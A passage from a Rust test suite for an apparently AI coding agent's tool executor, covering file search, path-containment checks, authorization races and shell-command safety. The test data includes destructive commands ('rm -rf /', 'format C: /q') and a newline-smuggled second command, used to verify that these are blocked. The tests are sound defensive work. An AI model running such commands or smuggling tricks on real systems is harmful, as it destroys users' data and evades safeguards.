        content.contains("路径提示"),
        "前缀目录不存在时必须给出路径提示: {content}"
    );
    assert!(
        content.contains("sinocode-cli"),
        "必须列出真实存在的同级目录: {content}"
    );
}

/// v1.0.462：只给 file_pattern（无 content/pattern）时应直接按文件名 glob 成功，
/// 而不是用「缺少 pattern」挡下首次调用。
///
/// 会话实证（2026-10-12 20:24 后）：`{"file_pattern":"routes.php","path":"...config"}`
/// 被教学报错挡下，模型不得不再花一轮改成 pattern —— 容错别名比报错教学更省。
#[tokio::test]
async fn test_search_files_file_pattern_only_treated_as_glob() {
    let temp_dir = tempfile::tempdir().unwrap();
    tokio::fs::write(temp_dir.path().join("routes.php"), b"<?php")
        .await
        .unwrap();
    tokio::fs::write(temp_dir.path().join("other.php"), b"")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "search_files",
            &serde_json::json!({
                "file_pattern": "routes.php",
                "path": temp_dir.path().to_string_lossy()
            }),
        )
        .await
        .unwrap();

    assert!(
        result.success,
        "只传 file_pattern 应容错为文件名 glob: {:?}",
        result.error
    );
    let content = result.content.unwrap();
    assert!(content.contains("routes.php"), "{}", content);
    assert!(
        !content.contains("other.php"),
        "只应命中 routes.php: {}",
        content
    );
    assert!(
        content.contains("参数提示"),
        "结果应附参数分工教学: {}",
        content
    );
}

/// v1.0.462：path 不存在（且形似文件）时必须返回可执行引导，
/// 而不是透出 rg 的原始 `IO error ... os error 2`（会话实证失败 call_a294d3...）。
#[tokio::test]
async fn test_search_files_missing_path_gives_actionable_error() {
    let temp_dir = tempfile::tempdir().unwrap();
    let missing = temp_dir.path().join("database.sql");

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // 内容搜索与文件名搜索两条路径都要在派发 rg 前拦住
    let cases = [
        serde_json::json!({"content": "prepay_balance", "path": missing.to_string_lossy()}),
        serde_json::json!({"pattern": "*.sql", "path": missing.to_string_lossy()}),
    ];
    for args in cases {
        // 路径不存在在执行层以 Err(ToolError) 返回（由调度层转成失败工具结果）
        let err = match executor.execute("search_files", &args).await {
            Ok(r) => {
                assert!(!r.success, "path 不存在不应成功");
                r.error.unwrap_or_default()
            }
            Err(e) => format!("{e}"),
        };
        assert!(err.contains("不存在") && err.contains("目录"), "{}", err);
        assert!(
            err.contains("文件"),
            "形似文件的路径必须点明 path 不能是文件: {}",
            err
        );
    }
}

// 多行正则检测（rg 需要 -U）+ path 直接指向单个文件的内容搜索。
#[tokio::test]
async fn test_search_files_multiline_pattern_and_single_file_path() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file = temp_dir.path().join("multi.rs");
    tokio::fs::write(&file, "let a = 1;\nif a {\n    do_thing();\n}\n")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // pattern 含 `\n` 转义 → rg 必须开启 --multiline；path 指向文件本身
    let result = executor
        .execute(
            "search_files",
            &serde_json::json!({
                "content": "a \\{\\s*\\n\\s*do_thing",
                "path": file.to_string_lossy(),
            }),
        )
        .await
        .unwrap();

    assert!(
        result.success,
        "多行正则 + 文件路径不应失败: {:?}",
        result.error
    );
    let content = result.content.unwrap();
    assert!(content.contains("1 matches"), "{}", content);
    assert!(
        content.contains("multi.rs:2"),
        "应展示文件名与命中行号（match 起始行）: {}",
        content
    );
}

// 文件名 glob 搜索时 path 误传为单个文件：按所在目录检索，而不是报错或空结果。
#[tokio::test]
async fn test_search_files_glob_with_file_path_uses_parent_dir() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file = temp_dir.path().join("routes.php");
    tokio::fs::write(&file, "<?php").await.unwrap();
    tokio::fs::write(temp_dir.path().join("other.php"), "")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "search_files",
            &serde_json::json!({
                "pattern": "*.php",
                "path": file.to_string_lossy(),
            }),
        )
        .await
        .unwrap();

    assert!(result.success, "{:?}", result.error);
    let content = result.content.unwrap();
    assert!(content.contains("routes.php"), "{}", content);
    assert!(content.contains("other.php"), "{}", content);
}

#[test]
fn test_pattern_needs_multiline_detection() {
    use crate::executor::list_grep::pattern_needs_multiline;
    assert!(pattern_needs_multiline("a\\nb"));
    assert!(pattern_needs_multiline("a\nb"));
    assert!(pattern_needs_multiline("a\\rb"));
    assert!(!pattern_needs_multiline("foo.*bar"));
    assert!(!pattern_needs_multiline("pnt_turn_pending = false;\\s*"));
}

// ── analyze_project_structure 测试 ──

// ── run_command cwd 回退测试 ──

#[tokio::test]
async fn test_run_command_falls_back_when_cwd_missing() {
    let temp_dir = tempfile::tempdir().unwrap();
    // cwd 指向不存在的目录，应回退到项目根目录并成功执行
    let missing_cwd = temp_dir.path().join("does_not_exist");

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
            .execute(
                "run_command",
                &serde_json::json!({"command": "echo ok", "cwd": missing_cwd.to_string_lossy().to_string()}),
            )
            .await
            .unwrap();

    assert!(result.success, "cwd 不存在也应成功执行: {:?}", result.error);
    let content = result.content.unwrap_or_default();
    assert!(
        content.contains("回退到项目根目录"),
        "应提示 cwd 回退，实际: {}",
        content
    );
}

// ── path_lexically_within 单元测试 ──

#[test]
fn test_path_lexically_within() {
    use std::path::Path;

    let root = Path::new("/project");
    assert!(super::path_lexically_within(Path::new("/project"), root));
    assert!(super::path_lexically_within(
        Path::new("/project/src"),
        root
    ));
    assert!(super::path_lexically_within(
        Path::new("/project/src/main.rs"),
        root
    ));
    assert!(!super::path_lexically_within(Path::new("/other"), root));
    assert!(!super::path_lexically_within(
        Path::new("/projectxyz"),
        root
    ));
    assert!(!super::path_lexically_within(Path::new("/"), root));

    #[cfg(windows)]
    {
        let root_w = Path::new("E:\\develop\\sinocode");
        assert!(super::path_lexically_within(
            Path::new("E:\\develop\\sinocode\\gui\\src\\App.tsx"),
            root_w
        ));
        // Windows 大小写不敏感：SinoCode 应视为 sinocode
        assert!(super::path_lexically_within(
            Path::new("E:\\develop\\SinoCode"),
            root_w
        ));
    }
}

/// `strip_prefix_compat` 必须与 `path_lexically_within` 同口径：
/// 原生 `Path::strip_prefix` 在 Windows 上区分大小写，而包含性判断不区分，
/// 两者不一致会让「路径在项目内」的判定在后续 strip 时失败。
#[test]
fn test_strip_prefix_compat_matches_within_semantics() {
    use std::path::Path;

    // Unix 语义（大小写敏感）下二者一致
    let root = Path::new("/project");
    assert_eq!(
        super::strip_prefix_compat(Path::new("/project/src/main.rs"), root),
        Some(Path::new("src/main.rs").to_path_buf())
    );
    assert_eq!(
        super::strip_prefix_compat(Path::new("/other/x"), root),
        None
    );
    assert_eq!(
        super::strip_prefix_compat(root, root),
        Some(Path::new("").to_path_buf())
    );

    // Windows 大小写不敏感：包含性为真时 strip 必须也成功
    #[cfg(windows)]
    {
        let root_w = Path::new("E:\\develop\\sinocode");
        let full_w = Path::new("E:\\develop\\SinoCode\\gui\\src\\App.tsx");
        assert!(super::path_lexically_within(full_w, root_w));
        assert_eq!(
            super::strip_prefix_compat(full_w, root_w),
            Some(Path::new("gui/src/App.tsx").to_path_buf()),
            "大小写不一致时 strip_prefix_compat 不应失去相对路径"
        );
    }
}

// ── R13-DEEP-004 回归：空 root 的「空真」语义 ──

/// R13-DEEP-004：`path_lexically_within` 对空 root 的**空真**是**刻意行为**。
///
/// `working_dir = "."` 经 [`normalize_path`] 过滤掉 `CurDir` 后得到**空路径**。
/// 此时相对路径分支算出的 `full_path` 形如 `"notes.txt"`、`root` 为 `""`。
/// 若返回 `false`，一切相对路径都会被误判为「路径超出项目范围」
/// —— 而它明明就在当前目录内。
///
/// 注意：真实调用方传入的 root **总是 normalize 过的**
/// （`resolve_path` 里 `strip_verbatim_prefix(&normalize_path(&working_dir))`），
/// 所以本测试也按同样方式先 normalize，否则测的是不存在的输入。
#[test]
fn test_path_lexically_within_empty_root_is_vacuously_true_by_design() {
    use std::path::Path;

    let norm = |s: &str| super::strip_verbatim_prefix(&super::normalize_path(Path::new(s)));

    // working_dir 的几种写法，规范化后都得到空 root
    for wd in [".", "./", "", "./."] {
        let root = norm(wd);
        assert!(
            root.as_os_str().is_empty(),
            "working_dir {:?} 规范化后应为空路径，实际 {:?}",
            wd,
            root
        );
        // 空 root + 相对路径 → true（首启态相对路径必须可用）
        assert!(
            super::path_lexically_within(Path::new("notes.txt"), &root),
            "空 root（由 {:?} 规范化而来）+ 相对路径应判为在根内",
            wd
        );
    }

    // 对照：非空 root 的既有行为不受影响
    assert!(super::path_lexically_within(
        Path::new("/project/src/main.rs"),
        Path::new("/project")
    ));
    assert!(!super::path_lexically_within(
        Path::new("/other"),
        Path::new("/project")
    ));
}

/// `strip_verbatim_prefix` 必须把 `\\?\UNC\srv\share\…` 还原成 `\\srv\share\…`。
///
/// 回归：旧实现只剥 `\\?\`，网络共享上的项目根经 `canonicalize` 后是
/// `\\?\UNC\srv\share\proj`，剥完变成 `UNC\srv\share\proj`（既非 UNC 也非盘符），
/// 与模型传入的 `\\srv\share\proj\a.txt` 永远比不上 → 项目内文件被误判越界，
/// 所有读写都报 PermissionDenied。同仓 `file_mutation_queue.rs` 早已按此口径实现。
#[test]
fn test_strip_verbatim_prefix_restores_unc_paths() {
    use std::path::{Path, PathBuf};

    let strip = |s: &str| super::strip_verbatim_prefix(Path::new(s));

    // UNC：剥前缀后必须还原双反斜杠，而不是留下 `UNC\...`
    assert_eq!(
        strip(r"\\?\UNC\srv\share\proj\a.txt"),
        PathBuf::from(r"\\srv\share\proj\a.txt")
    );
    // 盘符 verbatim：既有行为不变
    assert_eq!(
        strip(r"\\?\E:\develop\proj\a.txt"),
        PathBuf::from(r"E:\develop\proj\a.txt")
    );
    // 无前缀：原样返回
    assert_eq!(
        strip(r"E:\develop\proj\a.txt"),
        PathBuf::from(r"E:\develop\proj\a.txt")
    );

    // 边界判定：还原后的 UNC 根必须能容纳其下的文件。
    // UNC/verbatim 的「组件」语义是 Windows 专属：std::path 只在 Windows 把
    // `\\srv\share\…` 解析成 Prefix(UNC)+Normal…；Linux 上整串是单个文件名组件，
    // path_lexically_within 按 POSIX 语义逐段比较必然不等。故边界断言只在 Windows
    // 跑（与同文件 test_strip_prefix_compat_matches_within_semantics 的 cfg 块同口径）；
    // 上面 1–3 的 strip 还原是纯字符串逻辑，跨平台均验证。
    #[cfg(windows)]
    {
        assert!(
            super::path_lexically_within(
                &strip(r"\\?\UNC\srv\share\proj\a.txt"),
                &strip(r"\\?\UNC\srv\share\proj")
            ),
            "UNC 项目根下的文件必须判为在根内"
        );
        assert!(
            !super::path_lexically_within(
                &strip(r"\\?\UNC\srv\share\other\a.txt"),
                &strip(r"\\?\UNC\srv\share\proj")
            ),
            "UNC 相邻目录不得判为在根内"
        );
    }
}

/// R13-DEEP-004 回归：`working_dir = "."` + **绝对**路径必须被拒且**不得递归**。
///
/// 这是本次崩溃的**真实触发条件**：
/// `ToolContext::default()` 的 `working_dir` 就是 `"."`，而 GUI 在
/// `project_root` 未配置时同样回退为 `"."`。此时 `normalize_path(".")`
/// 得到空路径；`strip_prefix("")` 会原样返回绝对路径，
/// 若无终止条件则构成永不终止的自递归。
///
/// 修复前本测试会**爆栈并杀死整个测试进程**（故它同时是「修前失败、
/// 修后通过」的判据）；修复后应快速返回 `Err`。
#[test]
fn test_resolve_path_with_dot_working_dir_does_not_recurse_forever() {
    use std::time::{Duration, Instant};

    let context = ToolContext {
        working_dir: ".".to_string(),
        skip_approval: true,
        ..Default::default()
    };

    // 一个与工作目录无关的绝对路径（无论本机是否存在，都不应导致递归）
    let abs = if cfg!(windows) {
        "C:\\Windows\\System32\\drivers\\etc\\hosts"
    } else {
        "/etc/hosts"
    };

    let start = Instant::now();
    let result = super::resolve_path(abs, &context);
    let elapsed = start.elapsed();

    // 关键：必须在合理时间内返回（修复前是永不终止 → 爆栈）
    assert!(
        elapsed < Duration::from_secs(5),
        "resolve_path 疑似无限递归，耗时 {:?}",
        elapsed
    );

    // 且必须显式报错，而不是把未校验的绝对路径放行
    assert!(
        result.is_err(),
        "工作目录退化为空时，绝不能放行绝对路径（安全底线），实际: {:?}",
        result.ok()
    );
}

/// R13-DEEP-004 回归补充：`working_dir = "."` 时，**相对**路径仍应可用。
///
/// 空 root 的终止条件只针对「strip 后仍是绝对路径」的情形，
/// 不应误伤「相对当前目录」这一正常用法（首启态很常见）。
#[test]
fn test_resolve_path_with_dot_working_dir_allows_relative_path() {
    let context = ToolContext {
        working_dir: ".".to_string(),
        skip_approval: true,
        ..Default::default()
    };
    // 相对路径不含 `..`，不应因权限被拒
    let r = super::resolve_path("some_relative_file.txt", &context);
    assert!(
        r.is_ok(),
        "working_dir=\".\" 时普通相对路径应可解析，实际: {:?}",
        r.err().map(|e| e.to_string())
    );
}

// ── v1.0.709 B2：current_tool_name 槽位粘滞 + 并发污染 ──

/// B2 回归①：工具执行收口后，`current_tool_name` 槽位必须清回 `None`、
/// 在飞计数归零——否则执行器空闲后槽位残留上一工具名，未授权路径
/// （undo/redo 快照等直调 `resolve_path`）会误命中 `runtime_overrides`
/// 宽松分支（旧实现粘滞：script 批准后第 2 趟 grep_lines 语义漂移）。
#[tokio::test]
async fn b2_stale_tool_slot_cleared_after_execution() {
    let temp = TempDir::new().unwrap();
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp.path()));

    // 「write_file 已被用户授权」状态：执行期宽松分支依赖槽位命中 overrides
    executor
        .context()
        .runtime_overrides
        .write()
        .unwrap_or_else(|e| e.into_inner())
        .insert("write_file".to_string());

    let result = executor
        .execute(
            "write_file",
            &serde_json::json!({"file_path": "b2_out.txt", "content": "data"}),
        )
        .await;
    assert!(
        result.is_ok(),
        "授权工具写项目内文件应成功: {:?}",
        result.err()
    );

    // 收口后槽位必须清零（RAII 守卫），在飞计数归零
    assert!(
        executor
            .context()
            .current_tool_name
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .is_none(),
        "执行结束后 current_tool_name 必须还原为 None（旧实现粘滞残留工具名）"
    );
    assert_eq!(
        executor
            .context()
            .tool_exec_inflight
            .load(std::sync::atomic::Ordering::Acquire),
        0,
        "执行结束后在飞计数必须归零"
    );

    // 粘滞消除的语义证明（保持默认 recommended 模式：全权下严格/宽松分支
    // 都放行项目外路径，失去区分度，不能当判据）：同一 context 的 overrides
    // 里仍有 write_file，直调 resolve_path 走严格分支必须拒绝项目外路径；
    // 若槽位残留 Some("write_file")，宽松分支条件「槽位∈overrides」会命中
    // 并放行——正是旧实现的粘滞漏洞面。
    let outside = if cfg!(windows) {
        r"C:\outside_b2_probe\x.txt"
    } else {
        "/outside_b2_probe/x.txt"
    };
    let denied = super::resolve_path(outside, executor.context());
    assert!(
        denied.is_err(),
        "槽位清零后直调 resolve_path 必须走严格分支拒绝项目外路径，实际: {:?}",
        denied
    );
}

/// B2 回归②：在飞 ≥2（并行批次/嵌套调用）时 `resolve_path` 必须保守走
/// 严格分支——槽位值可能属于另一个并行工具，命中 overrides 不能证明
/// 「当前调用」被授权；单条在飞时槽位可信，保持宽松语义。
#[test]
fn b2_concurrent_inflight_forces_strict_resolve() {
    let temp = TempDir::new().unwrap();
    let context = test_context(temp.path());
    context
        .runtime_overrides
        .write()
        .unwrap_or_else(|e| e.into_inner())
        .insert("write_file".to_string());
    // 保持默认 recommended 模式（test_context 初值）：严格分支拒项目外、
    // 宽松分支放行，两分支可区分。全权下严格分支也放行项目外，失去判据。
    let outside = if cfg!(windows) {
        r"C:\outside_b2_probe\y.txt"
    } else {
        "/outside_b2_probe/y.txt"
    };

    // 模拟并行批次：槽位被某在飞工具占有 + 在飞计数 ≥2
    *context
        .current_tool_name
        .write()
        .unwrap_or_else(|e| e.into_inner()) = Some("write_file".to_string());
    context
        .tool_exec_inflight
        .store(2, std::sync::atomic::Ordering::Release);

    let strict = super::resolve_path(outside, &context);
    assert!(
        strict.is_err(),
        "在飞≥2 时即使槽位工具已授权也必须走严格分支（并行污染防护），实际: {:?}",
        strict
    );

    // 单条在飞：槽位可信，宽松分支放行项目外路径
    context
        .tool_exec_inflight
        .store(1, std::sync::atomic::Ordering::Release);
    let lenient = super::resolve_path(outside, &context);
    assert!(
        lenient.is_ok(),
        "单条在飞且槽位工具已授权时，宽松分支应放行项目外路径，实际: {:?}",
        lenient.err()
    );
}

// ── search_content 测试 ──

#[tokio::test]
async fn test_search_content() {
    // v1.0.388：search_content 已废弃，内容搜索统一走 search_files 的 content 参数。
    let temp_dir = tempfile::tempdir().unwrap();
    tokio::fs::write(temp_dir.path().join("a.txt"), "hello world\nfoo bar")
        .await
        .unwrap();
    tokio::fs::write(temp_dir.path().join("b.txt"), "no match here")
        .await
        .unwrap();
    tokio::fs::write(temp_dir.path().join("c.txt"), "hello rust")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute("search_files", &serde_json::json!({"content": "hello"}))
        .await
        .unwrap();

    assert!(result.success);
    let content = result.content.unwrap();
    assert!(content.contains("a.txt"));
    assert!(content.contains("c.txt"));
    assert!(!content.contains("b.txt"));
}

/// v1.0.224：git 命令纳入命令白名单——配置白名单但不含 git 时
/// `git status`（经 run_command）应被拒绝；含 git* 通配时放行；未配置白名单时不限制。
/// v1.0.388：专用 git_status 工具已废弃，git 一律走 run_command。
#[tokio::test]
async fn test_git_tools_respect_command_whitelist() {
    let temp_dir = tempfile::tempdir().unwrap();

    // 场景 1：白名单不含 git → git status 被拒绝
    {
        let mut ctx = test_context(temp_dir.path());
        ctx.allowed_commands = Some(vec!["cargo".to_string(), "node".to_string()]);
        let registry = Arc::new(ToolRegistry::default());
        let executor = ToolExecutor::new(registry, ctx);
        let result = executor
            .execute("run_command", &serde_json::json!({"command": "git status"}))
            .await;
        assert!(result.is_err(), "白名单不含 git 时应拒绝: {:?}", result);
        let err = result.unwrap_err().to_string();
        assert!(err.contains("白名单"), "错误信息应说明白名单限制: {}", err);
    }

    // 场景 2：白名单含 git* 通配 → git status 放行（tempdir 非仓库时 git 本身会失败，
    // 但不应报白名单错误）
    {
        let mut ctx = test_context(temp_dir.path());
        ctx.allowed_commands = Some(vec!["git*".to_string()]);
        let registry = Arc::new(ToolRegistry::default());
        let executor = ToolExecutor::new(registry, ctx);
        let result = executor
            .execute("run_command", &serde_json::json!({"command": "git status"}))
            .await
            .unwrap();
        // 通过了白名单检查（无论 git 命令本身是否成功，都不应报"不在白名单中"）
        let msg = format!("{:?}{:?}", result.error, result.content);
        assert!(!msg.contains("白名单"), "git* 通配应放行: {}", msg);
    }
}

// R22 回归：search_in_file 的搜索关键词参数必须同时兼容 `pattern` 与 `query`。
// 此前的 bug：registry schema 里 `required: ["query"]`，模型只传 `pattern` 时
// 会被 schema 校验拒绝，而 `query` 能成功。现已将 required 置空、
// executor 用 get_pattern_arg（pattern→query→search 优先解析）。
#[tokio::test]
async fn test_search_in_file_pattern_query_alias() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file = temp_dir.path().join("search.rs");
    tokio::fs::write(&file, "fn main() {\n    let x = Foo::bar();\n}\n")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // 用 `pattern` 参数必须成功
    let res_pattern = executor
        .execute(
            "search_in_file",
            &serde_json::json!({
                "file_path": "search.rs",
                "pattern": "Foo",
            }),
        )
        .await
        .unwrap();
    assert!(
        res_pattern.success,
        "pattern 参数应成功: {:?}",
        res_pattern.content
    );
    assert!(res_pattern.content.unwrap().contains("Foo"));

    // 用 `query` 参数也必须成功
    let res_query = executor
        .execute(
            "search_in_file",
            &serde_json::json!({
                "path": "search.rs",
                "query": "Foo",
            }),
        )
        .await
        .unwrap();
    assert!(
        res_query.success,
        "query 参数应成功: {:?}",
        res_query.content
    );

    // 两个都没传时报缺参（executor 抛 InvalidArguments 错误）
    let res_missing = executor
        .execute(
            "search_in_file",
            &serde_json::json!({"file_path": "search.rs"}),
        )
        .await;
    assert!(
        res_missing.is_err(),
        "缺关键词应报错，实际: {:?}",
        res_missing
    );
}

// v1.0.199 回归：search_in_file 收到目录参数时不再报 os error 5（拒绝访问），
// 而是递归搜索目录下的文本文件。源自真实会话：模型传项目根/ui 目录导致连续失败。

// v1.0.199 回归：git 工具在非 git 仓库目录下返回一句友好中文提示，
// 不再把整页 git usage 帮助文本倾倒进上下文。
// v1.0.388：专用 git_* 工具已移出注册表，直接对保留的 git_log 处理器回归。

// ── run_command 测试 ──

#[tokio::test]
async fn test_run_command_basic() {
    let temp_dir = tempfile::tempdir().unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // 使用跨平台的 echo 命令
    let result = executor
        .execute("run_command", &serde_json::json!({"command": "echo hello"}))
        .await
        .unwrap();

    assert!(result.success);
    let content = result.content.unwrap();
    assert!(content.contains("hello"));
}

// R19 回归：Windows 上 `cmd /C echo` 在管道 stdio + CREATE_NO_WINDOW（不叠加
// DETACHED_PROCESS）下必须快速退出。实测 DETACHED_PROCESS 组合会导致命令挂起。
#[cfg(target_os = "windows")]
#[test]
#[allow(clippy::zombie_processes)]
fn test_run_command_cmd_join_nowindow_no_hang() {
    use std::os::windows::process::CommandExt;
    let mut cmd = std::process::Command::new("cmd");
    cmd.args(["/C", "echo hello"])
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .creation_flags(0x08000000); // 仅 CREATE_NO_WINDOW
    let mut child = cmd.spawn().unwrap();
    let t = std::time::Instant::now();
    let mut stdout = Vec::new();
    while t.elapsed().as_secs() < 5 {
        match child.try_wait().unwrap() {
            Some(_) => {
                use std::io::Read;
                child
                    .stdout
                    .take()
                    .unwrap()
                    .read_to_end(&mut stdout)
                    .unwrap();
                break;
            }
            None => std::thread::sleep(std::time::Duration::from_millis(40)),
        }
    }
    let _ = child.kill();
    let out = String::from_utf8_lossy(&stdout);
    assert!(
        out.contains("hello"),
        "CREATE_NO_WINDOW + 管道 stdio 下 cmd /C echo 应正常输出，实际: {:?} (elapsed {:?})",
        out,
        t.elapsed()
    );
}

/// v1.0.326：Windows 上只要系统装了 PowerShell 7（PATH 或固定路径），
/// shell 探测就必须选 pwsh，禁止静默回退 5.1。
#[cfg(target_os = "windows")]
#[test]
fn test_windows_shell_prefers_pwsh7_when_installed() {
    let shell = windows_shell_program();
    assert!(!shell.is_empty());
    // 探测系统是否真的装有 pwsh（PATH 或任一固定候选路径）
    let mut pwsh_exists = false;
    if let Some(path_var) = std::env::var_os("PATH") {
        pwsh_exists |= std::env::split_paths(&path_var).any(|d| d.join("pwsh.exe").is_file());
    }
    for env_key in ["ProgramFiles", "ProgramW6432"] {
        if let Some(pf) = std::env::var_os(env_key) {
            let p = PathBuf::from(pf)
                .join("PowerShell")
                .join("7")
                .join("pwsh.exe");
            if p.is_file() {
                pwsh_exists = true;
            }
        }
    }
    for drive in ['C', 'D', 'E'] {
        let p1 = PathBuf::from(format!("{drive}:\\ProgramFiles\\pwsh\\7\\pwsh.exe"));
        let p2 = PathBuf::from(format!("{drive}:\\Program Files\\PowerShell\\7\\pwsh.exe"));
        if p1.is_file() || p2.is_file() {
            pwsh_exists = true;
        }
    }
    if pwsh_exists {
        assert!(
            Path::new(&shell)
                .file_name()
                .is_some_and(|n| n == "pwsh.exe")
                || shell == "pwsh",
            "已安装 PowerShell 7 时必须选用 pwsh，实际: {}",
            shell
        );
    }
}

/// v1.0.326 事故回归（2026-09-17 csip-php 会话）：
/// 模型通过 run_command 执行 `php -r 'echo "带双引号的内联代码";'` 时，
/// Windows PowerShell 5.1 会错误剥离内嵌双引号导致 PHP Parse error，连续失败。
/// 换 pwsh 7 后必须成功。php 不在 PATH 的机器自动跳过（不断言失败）。
#[cfg(target_os = "windows")]
#[tokio::test]
async fn test_run_command_native_inline_php_quotes() {
    // php 不存在则跳过
    if std::process::Command::new("php")
        .arg("-v")
        .output()
        .is_err()
    {
        eprintln!("跳过：未安装 php");
        return;
    }
    // 未装 pwsh 7 时本断言无意义（5.1 已知失败），跳过
    let shell_name = windows_shell_program();
    if Path::new(&shell_name)
        .file_name()
        .is_none_or(|n| n != "pwsh.exe")
        && shell_name != "pwsh"
    {
        eprintln!("跳过：未检测到 PowerShell 7");
        return;
    }

    // 本用例专测 PowerShell 7 的引号处理，显式构造 PS 上下文（默认已是 Git Bash）。
    let ps_ctx = ToolContext::default();
    ps_ctx.set_shell_kind(ShellKind::PowerShell);
    let (shell, mut args) = run_command_shell_for(&ps_ctx);
    // 与会话中失败命令同形态：单引号包裹、内嵌双引号的 PHP 一行代码
    args.push(encoded_command_arg(
        &shell,
        r#"php -r 'echo "pwsh-inline-ok" . PHP_EOL;'"#,
    ));
    let output = crate::process_tree::run_command_with_process_tree(
        &shell,
        &args,
        std::path::Path::new("."),
        Duration::from_secs(30),
    )
    .await
    .expect("命令应能启动");
    let stdout = crate::decode_output(&output.stdout);
    assert!(
        output.status.success(),
        "php -r 内联脚本应在 pwsh 7 下成功，stdout={:?} stderr={:?}",
        stdout,
        crate::decode_output(&output.stderr)
    );
    assert!(
        stdout.contains("pwsh-inline-ok"),
        "应输出脚本内容，实际: {:?}",
        stdout
    );
}

// R9-F8: split_command_chain 单元测试 - 安全关键函数必须有测试覆盖
#[test]
fn test_split_command_chain_single_command() {
    assert_eq!(split_command_chain("echo hello"), vec!["echo hello"]);
}

#[test]
fn test_split_command_chain_double_and() {
    assert_eq!(
        split_command_chain("echo a && echo b"),
        vec!["echo a", "echo b"]
    );
}

#[test]
fn test_split_command_chain_double_or() {
    assert_eq!(
        split_command_chain("echo a || echo b"),
        vec!["echo a", "echo b"]
    );
}

#[test]
fn test_split_command_chain_semicolon() {
    assert_eq!(
        split_command_chain("echo a; echo b"),
        vec!["echo a", "echo b"]
    );
}

#[test]
fn test_split_command_chain_pipe() {
    assert_eq!(
        split_command_chain("echo a | grep b"),
        vec!["echo a", "grep b"]
    );
}

#[test]
fn test_split_command_chain_double_quotes_preserve_separator() {
    // 引号内的 && 不应被拆分
    assert_eq!(
        split_command_chain(r#"echo "a && b""#),
        vec![r#"echo "a && b""#]
    );
}

#[test]
fn test_split_command_chain_single_quotes_preserve_separator() {
    // 单引号内的 && 不应被拆分
    assert_eq!(split_command_chain("echo 'a && b'"), vec!["echo 'a && b'"]);
}

#[test]
fn test_split_command_chain_empty() {
    assert!(split_command_chain("").is_empty());
    assert!(split_command_chain("   ").is_empty());
}

#[test]
fn test_split_command_chain_multiple_separators() {
    assert_eq!(
        split_command_chain("a && b || c ; d"),
        vec!["a", "b", "c", "d"]
    );
}

/// 换行是 POSIX shell / PowerShell 的命令分隔符：`split_whitespace` 会把
/// 多行命令折叠成一个字符串，导致第二行的破坏性命令绕过危险检测。
#[test]
fn test_split_command_chain_newline_is_separator() {
    assert_eq!(
        split_command_chain("echo hi\nrm -rf /"),
        vec!["echo hi", "rm -rf /"]
    );
    assert_eq!(
        split_command_chain("echo hi\r\nrm -rf /"),
        vec!["echo hi", "rm -rf /"]
    );
}

/// 危险命令检测必须穿透换行：`echo ok\nrm -rf /` 的第二段是破坏性命令，
/// 不能被当成一条无害命令放行。
#[test]
fn test_dangerous_command_detects_newline_bypass() {
    let reason = dangerous_command_reason("echo ok\nrm -rf /");
    assert!(
        reason.is_some(),
        "换行后的 rm -rf 必须被识别为危险命令，实际返回 None（绕过）"
    );
    assert!(
        dangerous_command_reason("echo ok\r\nrm -rf /etc").is_some(),
        "CRLF 换行后的删系统目录必须被识别"
    );
}

/// v1.0.646 收窄：shutdown/reboot/Restart-Computer 可逆、属常规运维，
/// 不再硬拒（交由权限模式/审批管理）；灾难性命令仍硬拒。
#[test]
fn test_reversible_system_commands_not_hard_denied() {
    assert!(
        dangerous_command_reason("Restart-Computer -Force").is_none(),
        "Restart-Computer 可逆，不应硬拒"
    );
    assert!(
        dangerous_command_reason("Stop-Computer -Force").is_none(),
        "Stop-Computer 可逆，不应硬拒"
    );
    assert!(dangerous_command_reason("shutdown -h now").is_none());
    assert!(dangerous_command_reason("Get-ComputerInfo").is_none());
    // 灾难性底线不受收窄影响
    assert!(dangerous_command_reason("rm -rf /").is_some());
    assert!(dangerous_command_reason("format C: /q").is_some());
}

#[tokio::test]
async fn test_run_command_whitelist_blocks_unauthorized() {
    let temp_dir = tempfile::tempdir().unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let mut context = test_context(temp_dir.path());
    context.allowed_commands = Some(vec!["echo".to_string()]);
    let executor = ToolExecutor::new(registry, context);

    // 未授权命令（非破坏性）→ 返回 RequiresApproval，进入用户审批而非硬失败
    let args = serde_json::json!({"command": "rm -rf /tmp/test", "timeout": 10});
    let result = executor.execute("run_command", &args).await;
    let err = format!(
        "{}",
        result.expect_err("未授权命令应返回 RequiresApproval，而非 Ok(failure)")
    );
    assert!(
        err.contains("不在白名单中"),
        "期望错误信息包含'不在白名单中'，实际: {}",
        err
    );
}

#[tokio::test]
async fn test_run_command_destructive_blocked_not_approval() {
    let temp_dir = tempfile::tempdir().unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let mut context = test_context(temp_dir.path());
    // 即使白名单（明确）不含破坏性命令，破坏性命令仍硬拦截、绝不弹窗审批
    context.allowed_commands = Some(vec!["rm".to_string()]);
    let executor = ToolExecutor::new(registry, context);

    let result = executor
        .execute("run_command", &serde_json::json!({"command": "rm -rf /"}))
        .await
        .unwrap();
